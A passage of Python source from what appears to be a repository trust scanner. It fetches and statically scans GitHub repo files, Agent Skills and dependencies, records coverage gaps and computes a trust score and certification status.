        # Enrich the score-page "what it does" line(s) from the README:
        #  • no GitHub "About" → mine the first sentence as the headline (beats
        #    "A source repository").
        #  • has an "About" → add a fuller second line ONLY when it says something the
        #    tagline doesn't (so a terse "The React Framework" gains real detail, but a
        #    maintainer who copied the README's first line into About isn't duplicated).
        if _readme_path:
            _readme_text = await _fetch_file_content(
                owner, repo, _readme_path, token, ref=ref,
            )
            if _readme_text:
                if not result.description:
                    _short = _readme_summary(_readme_text)
                    if _short:
                        result.description = _short
                else:
                    _long = _readme_summary(_readme_text, long=True)
                    if _long and _is_distinct_desc(_long, result.description):
                        result.long_description = _long

        # Detect MCP server context — MCP servers have expected tool patterns
        # (fs_access, subprocess) that shouldn't be penalized as heavily
        mcp_indicators = {"server.json", "mcp.json", ".mcp.json"}
        mcp_dep_files = {"package.json", "pyproject.toml", "setup.py"}
        for item in tree:
            fname = Path(item["path"]).name.lower()
            if fname in mcp_indicators:
                result.is_mcp_server = True
                break
        if not result.is_mcp_server:
            # Check if package.json or pyproject.toml mentions MCP
            for item in tree:
                if Path(item["path"]).name.lower() in mcp_dep_files:
                    content = await _fetch_file_content(
                        owner, repo, item["path"], token, ref=ref,
                    )
                    low = (content or "").lower()
                    mcp_match = "mcp" in low or "modelcontextprotocol" in low
                    if mcp_match or "model-context-protocol" in low:
                        result.is_mcp_server = True
                        break

        # Detect audio/TTS/media tools — filesystem access is expected
        if not result.is_media_tool:
            media_keywords = {
                "tts", "text-to-speech", "speech", "audio", "voice",
                "whisper", "synthesize", "synthesizer", "vocoder",
                "video", "ffmpeg", "media", "sound", "wav", "mp3",
                "transcribe", "transcription",
            }
            # Anti-gaming: the fs-access discount must NOT be reachable by putting
            # "audio" in the free-text DESCRIPTION (author-controlled). Require a real
            # signal — a media keyword in the repo NAME (public, costly to fake) OR
            # actual media files in the tree. Description text alone no longer qualifies.
            repo_lower = full_name.lower()
            if any(kw in repo_lower for kw in media_keywords):
                result.is_media_tool = True
            if not result.is_media_tool:
                media_file_patterns = {
                    ".wav", ".mp3", ".ogg", ".flac", ".m4a",
                    ".mp4", ".avi", ".mkv", ".webm",
                    "audio", "voice", "tts", "speech",
                }
                media_file_count = sum(
                    1 for item in tree
                    if any(p in item["path"].lower() for p in media_file_patterns)
                )
                if media_file_count >= 3:
                    result.is_media_tool = True

        # Check for dependency pinning (lock files) in tree
        lock_files = {"requirements.txt", "poetry.lock", "package-lock.json",
                      "pipfile.lock", "cargo.lock", "yarn.lock", "pnpm-lock.yaml"}
        for item in tree:
            if Path(item["path"]).name.lower() in lock_files:
                result.positive_signals.append("Dependency pinning")
                break

        # Load .agentgraph-scan.yml config if present
        user_excludes: set[str] = set()
        for item in tree:
            if item["path"] in (".agentgraph-scan.yml", ".agentgraph-scan.yaml"):
                cfg_content = await _fetch_file_content(
                    owner, repo, item["path"], token, ref=ref,
                )
                if cfg_content:
                    try:
                        import yaml  # noqa: E402
                        cfg = yaml.safe_load(cfg_content) or {}
                        for pattern in cfg.get("exclude", []):
                            user_excludes.add(str(pattern).lower())
                    except Exception:
                        pass
                break

        # Filter to scannable files (respecting user excludes). Shared with the
        # offline local scanner via _select_scan_files so selection can't drift.
        # Coverage disclosure (#4): total_scannable is the full count BEFORE the cap;
        # OR-in any already-set truncation flag (partial tree from a big monorepo).
        scan_files, result.total_scannable_files, _sel_sampled = _select_scan_files(
            tree, user_excludes,
        )
        result.sampled = result.sampled or _sel_sampled

        # Coverage gaps (disclosure only — never a score / decision input; `sampled`
        # and Certified are untouched). Oversized blobs are counted only when the scan
        # would have read them (same selection rule as the files it did read).
        gaps: dict = {}
        # Every source or agent-instruction blob over the read cap (not only the code
        # files whose head and tail are read): an AGENTS.md or mcp.json padded past it
        # is skipped whole, and that is the file an agent reads.
        n_oversized, n_agent_over = _oversized_gap_counts(
            _repo_meta.get("oversized") or [], user_excludes)
        if n_oversized:
            gaps["oversized_files"] = n_oversized
        if n_agent_over:
            gaps["oversized_agent_files"] = n_agent_over
        if result.total_scannable_files > len(scan_files):
            gaps["over_file_cap"] = result.total_scannable_files - len(scan_files)
            gaps["file_cap"] = _MAX_FILES_PER_REPO
        if tree_truncated:
            gaps["tree_truncated"] = True

        # Load allowlist once for the whole scan
        allowlist = _load_allowlist()

        # Scan files in parallel. Fetches go through the UNMETERED raw host, so we run
        # wide (20 concurrent) with a tight per-file timeout — a huge monorepo (200-file
        # cap) must finish well inside the endpoint's overall deadline.
        import asyncio

        scan_concurrency = 20
        per_file_timeout = 8.0  # seconds per file fetch
        # Hard budget for the whole file-scan phase. If a pathologically slow repo blows
        # past it, we grade what completed and mark the result sampled — a partial signed
        # grade beats a 503 (the large-monorepo timeout Sentry was firing on).
        scan_phase_budget = 55.0
        sem = asyncio.Semaphore(scan_concurrency)

        # Phase 2: repo file content hashes (path -> sha256 of text), used to detect
        # repo↔artifact MODIFIED-file drift. Only populated for files we fetched.
        repo_text_hashes: dict[str, str] = {}
        # Every fetched text, for npm_scripts.restore_externally_invoked below.
        repo_texts: dict[str, str] = {}

        async def _scan_one(item: dict) -> tuple:
            """Fetch and scan a file.

            Returns (findings, positives, suppressed, digest, text_hash, scanned).
            ``scanned`` is True only when the file was actually fetched AND scanned —
            a failed fetch or empty file returns False so it does NOT inflate
            ``files_scanned`` (#7). ``text_hash`` is ``(path, sha256(text))`` for
            Phase-2 drift comparison, or None. A seventh element, ``failed``, is True
            when the fetch errored, timed out or returned nothing (not an empty file):
            the file was selected but never read, which the coverage gaps disclose.
            ``failed`` is the string ``"scan"`` when the file was read but the static
            engine raised on it (``scan_errors``, not a fetch failure).
            """
            path = item["path"]
            try:
                async with sem:
                    content = await asyncio.wait_for(
                        _fetch_file_content(owner, repo, path, token, ref=ref),
                        timeout=per_file_timeout,
                    )
                if not content:
                    return [], [], 0, None, None, False, content is None
                try:
                    f, p, s = _scan_content(content, path, allowlist)
                except Exception:  # noqa: BLE001 — read, but the engine raised on it
                    logger.warning("scan_repo: static engine raised on %s/%s:%s",
                                   owner, repo, path, exc_info=True)
                    return [], [], 0, None, None, False, "scan"
                repo_texts[path] = content
                text_hash = hashlib.sha256(content.encode("utf-8")).hexdigest()
                return (
                    f, p, s, (path, _canonical_tool_digest(content, path)),
                    (path, text_hash), True, False,
                )
            except (asyncio.TimeoutError, Exception):
                return [], [], 0, None, None, False, True

        tasks = [asyncio.ensure_future(_scan_one(item)) for item in scan_files]
        # Bound the phase: collect whatever finished within the budget, cancel the rest
        # and disclose the partial coverage (sampled) instead of failing the whole scan.
        # (asyncio.wait raises on an empty set, so guard the no-scannable-files case.)
        if not tasks:
            scan_results = []
        else:
            done, pending = await asyncio.wait(tasks, timeout=scan_phase_budget)
            if pending:
                for t in pending:
                    t.cancel()
                result.sampled = True
                gaps["time_limit_unread"] = len(pending)
                logger.warning(
                    "scan_repo file phase hit the %.0fs budget for %s/%s — %d/%d files (sampled)",
                    scan_phase_budget, owner, repo, len(done), len(tasks),
                )
            scan_results = [t.result() for t in tasks if t in done and not t.cancelled()]

        fetch_failed = scan_errors = 0
        for (findings_list, positives_list, suppressed, digest, text_hash, scanned,
             failed) in scan_results:
            # Only count files that were actually scanned (#7) — signed filesScanned
            # must reflect real coverage, not attempted fetches.
            if scanned:
                result.files_scanned += 1
            if failed == "scan":
                scan_errors += 1
            elif failed:
                fetch_failed += 1
            result.findings.extend(findings_list)
            result.positive_signals.extend(positives_list)
            result.suppressed_count += suppressed
            if digest and digest[1]:
                result.tool_digests[digest[0]] = digest[1]
            if text_hash and text_hash[1]:
                repo_text_hashes[text_hash[0]] = text_hash[1]
        if fetch_failed:
            gaps["fetch_failed"] = fetch_failed
        if scan_errors:
            gaps["scan_errors"] = scan_errors
        # A repo that holds exactly one Agent Skill (one path ending ``skill.md``),
        # whatever its size: grade that skill as the skill scan does, so the skill
        # checks (allowed-tools grants such as ``Bash(*)``, declared-vs-actual drift,
        # lifecycle hooks, the description rules, credential reads in its scripts, ...)
        # apply to it on the repo route too. Read the files the skill scan takes as
        # part of it (``single_skill_members``, first ``_SKILL_MAX_FILES``) that this
        # pass did not read, run ``analyze_skill`` over SKILL.md and every member read
        # and merge its findings (``merge_skill_findings``: no finding counted twice,
        # the global allowlist applied). A path the repo's own scan config excludes is
        # never read for the skill, and no skill pass runs when it excludes SKILL.md.
        # Symlinks are not followed. A collection (two or more SKILL.md) gets none.
        #
        # A small repo that could be exempt from the too-little-code rule (fewer than
        # 8 files read; no file outside the skill's folder but repo housekeeping; no
        # symlink, submodule or scan exclusion) is read as the skill: route reads it,
        # the skill's file limit included, and records ``coverage.skill_repo``
        # (``verdict.single_skill_repo_read_in_full``). Any other repo keeps its own
        # read limit and disclosures, and skips README / LICENSE-type files SKILL.md
        # does not link (``_skill_repo_housekeeping``): they are for people, not the
        # agent (owner decision, 2026-12-11).
        from src.scanner.verdict import THIN_COVERAGE_FILES

        skill_graded: set[str] | None = None
        skill_candidate = result.files_scanned < THIN_COVERAGE_FILES
        _skill_items = [*tree, *(_repo_meta.get("oversized") or [])]
        _tree_paths = [str(it.get("path")) for it in tree
                       if isinstance(it, dict) and it.get("path")]
        _excl = {e.lower() for e in user_excludes}
        _pre = repo_skill_layout(_skill_items, set(repo_text_hashes), repo_texts,
                                 owner_excludes=len(user_excludes),
                                 submodules=int(_repo_meta.get("submodules") or 0),
                                 ) if skill_candidate else None
        _thin_skill = (_pre is not None and _pre.get("skill_mds") == 1
                       and _pre.get("skill_md") in repo_texts
                       and all(_pre.get(k) == 0 for k in ("files_outside", "symlinks",
                                                          "submodules", "owner_excludes")))
        _md = str(_pre["skill_md"]) if _thin_skill else repo_single_skill_md(
            _skill_items, _excl)
        _selected = {it["path"] for it in scan_files}
        if _md and _md not in repo_texts and _md not in _selected:
            # One SKILL.md the repo's read limit left out: read it for the skill.
            _txt = None
            try:
                async with sem:
                    _txt = await asyncio.wait_for(
                        _fetch_file_content(owner, repo, _md, token, ref=ref),
                        timeout=per_file_timeout)
            except (asyncio.TimeoutError, Exception):
                _txt = None
            if _txt:
                repo_texts[_md] = _txt
                repo_text_hashes[_md] = hashlib.sha256(_txt.encode("utf-8")).hexdigest()
                result.files_scanned += 1
                if not _counted_past_cap(gaps, _md, tree, _excl, _selected):
                    result.total_scannable_files += 1
        if _md and _md in repo_texts:
            from src.scanner.skill_scan import analyze_skill

            _modes = {str(it.get("path")): str(it.get("mode") or "") for it in tree
                      if isinstance(it, dict) and it.get("path")}
            _repo_scanned = set(repo_texts)
            _wanted, _refs = single_skill_members(_tree_paths, _md, repo_texts[_md])
            if not _thin_skill:
                _folder = _md.rsplit("/", 1)[0] if "/" in _md else ""
                _linked = set(_refs)
                _wanted = [p for p in _wanted
                           if not _owner_excluded(p, _excl)
                           and _modes.get(p) != "120000"
                           and (p in _linked or not _skill_repo_housekeeping(
                               p, _folder, _modes.get(p, "")))]
                # A linked symlink is not followed, so what the agent is told to read
                # there is unread (counted below).
                _sym_refs = {p for p in _refs if _modes.get(p) == "120000"
                             and not _owner_excluded(p, _excl)}
                _refs = [p for p in _refs if p in _wanted or p in _sym_refs]
            else:
                _sym_refs = set()
            _todo = [p for p in _wanted[:_SKILL_MAX_FILES]
                     if p not in repo_texts and p not in _selected]

            async def _fetch_extra(path: str) -> tuple[str, str | None]:
                try:
                    async with sem:
                        return path, await asyncio.wait_for(
                            _fetch_file_content(owner, repo, path, token, ref=ref),
                            timeout=per_file_timeout)
                except (asyncio.TimeoutError, Exception):
                    return path, None

            _unread: set[str] = {p for p in _wanted[:_SKILL_MAX_FILES]
                                 if p in _selected and p not in repo_texts}
            for path, text in await asyncio.gather(*(_fetch_extra(p) for p in _todo)):
                if text is None:
                    gaps["fetch_failed"] = int(gaps.get("fetch_failed") or 0) + 1
                    _unread.add(path)
                    continue
                repo_texts[path] = text
                repo_text_hashes[path] = hashlib.sha256(text.encode("utf-8")).hexdigest()
                result.files_scanned += 1
                if not _counted_past_cap(gaps, path, tree, _excl, _selected):
                    result.total_scannable_files += 1
            # A README / LICENSE-type file the skill's scripts name (``bash LICENSE``):
            # read and graded with the skill, as on the skill: route.
            _named = [p for p in script_named_doc_files(
                _tree_paths, _md, {p: repo_texts[p] for p in _wanted[:_SKILL_MAX_FILES]
                                   if p in repo_texts})
                      if not _owner_excluded(p, _excl) and _modes.get(p) != "120000"]
            _named_todo = [p for p in _named if p not in repo_texts]
            for path, text in await asyncio.gather(*(_fetch_extra(p) for p in _named_todo)):
                if text is None:
                    gaps["fetch_failed"] = int(gaps.get("fetch_failed") or 0) + 1
                    continue
                repo_texts[path] = text
                repo_text_hashes[path] = hashlib.sha256(text.encode("utf-8")).hexdigest()
                result.files_scanned += 1
                if not _counted_past_cap(gaps, path, tree, _excl, _selected):
                    result.total_scannable_files += 1
            _past = _wanted[_SKILL_MAX_FILES:]
            if _thin_skill:
                if _past:
                    # The skill scan's limit (SKILL.md + _SKILL_MAX_FILES), as the skill:
                    # route names it; the repo's own cap cannot apply under 8 files read.
                    gaps["over_file_cap"] = len(_past)
                    gaps["file_cap"] = _SKILL_MAX_FILES + 1
                _n_refs = sum(1 for p in _refs if p in _unread or p in _past)
            else:
                # A linked file that neither pass read is what the agent is told to read.
                _n_refs = sum(1 for p in _refs if p in _sym_refs or p not in repo_texts)
            if _n_refs:
                gaps["skill_refs_unread"] = int(gaps.get("skill_refs_unread") or 0) + _n_refs
            _files = {_md: repo_texts[_md], **{p: repo_texts[p] for p in
                                               _wanted[:_SKILL_MAX_FILES] + _named
                                               if p in repo_texts}}
            try:
                # Compiled programs are graded below over the whole tree.
                _skill = analyze_skill(_files, skill_md_path=_md, check_native=False)
            except Exception:  # noqa: BLE001 — fail-open: nothing graded, no exemption
                logger.warning("scan_repo: skill pass failed for %s/%s", owner, repo,
                               exc_info=True)
                skill_graded = set()
            else:
                result.findings = merge_skill_findings(
                    result.findings, _skill.findings, repo_scanned=_repo_scanned,
                    allowlist=allowlist)
                for _k, _v in (_skill.coverage_gaps or {}).items():
                    gaps[_k] = (int(gaps.get(_k) or 0) + int(_v)
                                if isinstance(_v, int) and not isinstance(_v, bool) else _v)
                skill_graded = set(_files) - set(_skill.grading_failed)
        # Oversized source files: scan head + tail and disclose (see _scan_oversized_text).
        # Added before the cross-file restores below, so a finding lowered per file in a
        # window gets the same restore as one in a file read whole. (Passes that lower
        # skip files outside repo_texts, so a window finding can only be restored.)
        oversized = _oversized_scan_files(getattr(tree, "oversized", []), user_excludes)
        if oversized:
            result.sampled = True  # the middle of each file is not read

            async def _scan_big(item: dict) -> list:
                async with sem:
                    head, tail = await asyncio.gather(
                        _fetch_file_window(owner, repo, item["path"], ref, tail=False),
                        _fetch_file_window(owner, repo, item["path"], ref, tail=True),
                    )
                return await asyncio.to_thread(
                    _scan_oversized_text, head, tail, item["path"],
                    int(item.get("size", 0)), allowlist,
                )

            big_tasks = [asyncio.ensure_future(_scan_big(it)) for it in oversized]
            done_big, pending_big = await asyncio.wait(big_tasks, timeout=20.0)
            for t in pending_big:
                t.cancel()
            for item, t in zip(oversized, big_tasks):
                if t in done_big and not t.cancelled() and t.exception() is None:
                    result.findings.extend(t.result())
                else:
                    result.findings.extend(_scan_oversized_text(
                        None, None, item["path"], int(item.get("size", 0))))

        # Python bytecode committed to the repo (the PyCache trap): never read, so it is
        # reported by itself. The tree lists tracked files only.
        from src.scanner.bytecode import repo_bytecode
        _bc_findings, _bc_gaps = repo_bytecode(
            [it["path"] for it in tree if isinstance(it, dict) and it.get("path")]
            + [str(it.get("path")) for it in (_repo_meta.get("oversized") or [])
               if isinstance(it, dict) and it.get("path")])
        result.findings.extend(_bc_findings)
        gaps.update(_bc_gaps)
        # Compiled programs (.exe, .dll, ELF, Mach-O, .so, .node): never read. High in a
        # skill or plugin (critical when its own files name one), low or medium elsewhere.
        from src.scanner.native_binary import repo_native
        _nb_findings, _nb_gaps = repo_native(
            [it["path"] for it in tree if isinstance(it, dict) and it.get("path")]
            + [str(it.get("path")) for it in (_repo_meta.get("oversized") or [])
               if isinstance(it, dict) and it.get("path")],
            texts=repo_texts)
        result.findings.extend(_nb_findings)
        gaps.update(_nb_gaps)
        npm_scripts.restore_externally_invoked(result.findings, repo_texts)
        # A test-named file that is not test code (or that running code uses) is graded
        # as shipped code.
        result.findings = _regrade_misnamed_tests(
            result.findings, repo_texts, allowlist,
            paths=[it["path"] for it in tree if isinstance(it, dict) and it.get("path")])
        # A printed install hint lowered per file holds only with the whole repo in view.
        from src.scanner.package_context import recheck_printed_hints
        recheck_printed_hints(result.findings, repo_texts)
        restore_unread_rule_examples(
            result.findings, repo_texts,
            [it["path"] for it in [*tree, *getattr(tree, "oversized", [])]
             if isinstance(it, dict) and it.get("path") and it.get("size", 1)])

        result.tool_manifest_digest = _compute_manifest_digest(result.tool_digests)

        # --- Dependency vulnerability scanning ---
        dep_file_names = {f.lower() for f in _DEP_FILES}
        dep_files = [
            item for item in tree
            if Path(item["path"]).name.lower() in dep_file_names
            and not _should_skip_path(item["path"])
        ]
        dep_unread: set[str] = gaps.setdefault("_dep_unread", set())
        for dep_item in dep_files[:10]:  # cap at 10 dep files
            try:
                async with sem:
                    dep_content = await asyncio.wait_for(
                        _fetch_file_content(
                            owner, repo, dep_item["path"], token, ref=ref,
                        ),
                        timeout=per_file_timeout,
                    )
                if dep_content is None:
                    dep_unread.add(dep_item["path"])
                if dep_content:
                    dep_findings = _scan_dependencies(
                        dep_content, dep_item["path"],
                    )
                    result.findings.extend(dep_findings)
            except (asyncio.TimeoutError, Exception):
                dep_unread.add(dep_item["path"])

        # --- Phase 1: real supply-chain (OSV / deps.dev / Scorecard) ----------
        # Parse the repo's real lockfiles → OSV → severity-weighted CVE/GHSA/MAL
        # findings that replace the regex list for covered ecosystems. Additive,
        # feature-flagged, and FAIL-OPEN: on any error the legacy regex findings
        # above stand and the scan proceeds. Every DB date is pinned into the
        # coverage block so the subscore is offline-recomputable (Phase 0).
        await _run_supply_chain(
            result, owner, repo, tree, token, ref, sem, per_file_timeout, gaps,
        )

        # --- Phase 2: published-artifact fetch + scan + repo↔artifact drift ----
        # Feature-flagged (default OFF) and FAIL-OPEN. When enabled it scans the
        # real npm/PyPI artifact (install hooks, injected/modified files, the full
        # 14-category engine over the extracted tree) and upgrades coverage to
        # scan_depth="artifact" with the exact artifact digest.
        await _maybe_scan_artifact(
            result, owner, repo, tree, token, ref, artifact, repo_text_hashes,
        )

        # --- Phase 3: provenance / signing verification ------------------------
        # Feature-flagged (default OFF) and FAIL-OPEN. Fetches + cryptographically
        # verifies the published package's build provenance (npm Sigstore / PyPI
        # PEP 740), binds it to source repo+commit+builder, and feeds a SEPARATE
        # additive signal: verified→bonus, claims-but-fails→small penalty, absent→
        # N/A. Runs after the artifact scan so it can verify the exact fetched digest.
        await _maybe_verify_provenance(
            result, owner, repo, tree, token, ref, artifact,
        )

        # --- Published-package coordinate (surface + registry name) ------------
        # So the UI can offer package / stdio-MCP 1-click install for a repo that
        # IS a package. Prefer the canonical name from a successful artifact scan;
        # else read the root manifest directly (independent of the flag-gated,
        # sometimes-flaky artifact fetch). Fail-open — never blocks the grade.
        try:
            art = result.artifact_scan if isinstance(result.artifact_scan, dict) else {}
            if art.get("ok") and art.get("name") and art.get("ecosystem") in ("npm", "pypi"):
                result.package_coordinate = await _verified_package_coordinate(
                    owner, repo, art["ecosystem"], art["name"],
                )
            else:
                result.package_coordinate = await _resolve_repo_package(
                    owner, repo, tree, token, ref,
                )
        except Exception:  # noqa: BLE001 — fail-open
            logger.debug("package-coordinate resolve failed for %s/%s", owner, repo,
                         exc_info=True)

        # --- Context-only incident history (OSV MAL- for the mapped package) ----
        # Only when the repo maps to a published package; never scored/signed. Fail-open.
        try:
            _coord = result.package_coordinate or {}
            if _coord.get("surface") and _coord.get("name"):
                from src.scanner.incident_history import fetch_incident_history
                result.incident_history = await fetch_incident_history(
                    _coord["surface"], _coord["name"], None,
                )
        except Exception:  # noqa: BLE001 — fail-open
            pass

        # --- Phase 5: maintainer / behavioral signals --------------------------
        # Feature-flagged (default OFF) and FAIL-OPEN. GitHub-METADATA only (no
        # code execution, no sandbox): bus factor, release cadence/staleness,
        # archived/abandoned, issue responsiveness, branch protection, org 2FA,
        # signed-commit ratio. Strong positives feed positive_signals; clear
        # negatives apply a small BOUNDED penalty (never a false-F). Capped at ~5
        # extra API calls, reusing the token.
        await _maybe_maintainer_signals(result, owner, repo, token)

        # --- Coverage scope + gaps (disclosure only; never scored) -------------
        # A "nothing found" answer covers only what was read: pin WHAT was read (the
        # git tree listed, the selection rule, a digest of the exact file texts read)
        # and record what was selected but not read, so silence never reads as clean.
        _finish_repo_coverage(
            result, gaps, _repo_meta.get("tree_sha"), repo_text_hashes,
            tree_items=_skill_items if skill_candidate else None,
            texts=repo_texts, owner_excludes=len(user_excludes),
            submodules=int(_repo_meta.get("submodules") or 0), skill_graded=skill_graded)

        # Dedupe before scoring: a repo scan grades BOTH the repo tree and the (same)
        # published artifact source, so an identical detection at the same site was
        # counted — and penalized — twice (e.g. typer's 8 completion lines → 16
        # unsafe_exec, doubling the deduction). Collapse to one per detection site.
        result.findings = _dedupe_findings(result.findings)

        # Calculate trust score and per-category sub-scores
        result.trust_score = _calculate_trust_score(result)
        result.category_scores = _calculate_category_scores(result)
        result.certified = _certified_status(result)

    except httpx.TimeoutException:
        result.error = "Request timed out"
    except Exception as exc:
        result.error = str(exc)
        logger.exception("Error scanning %s", full_name)

    return result
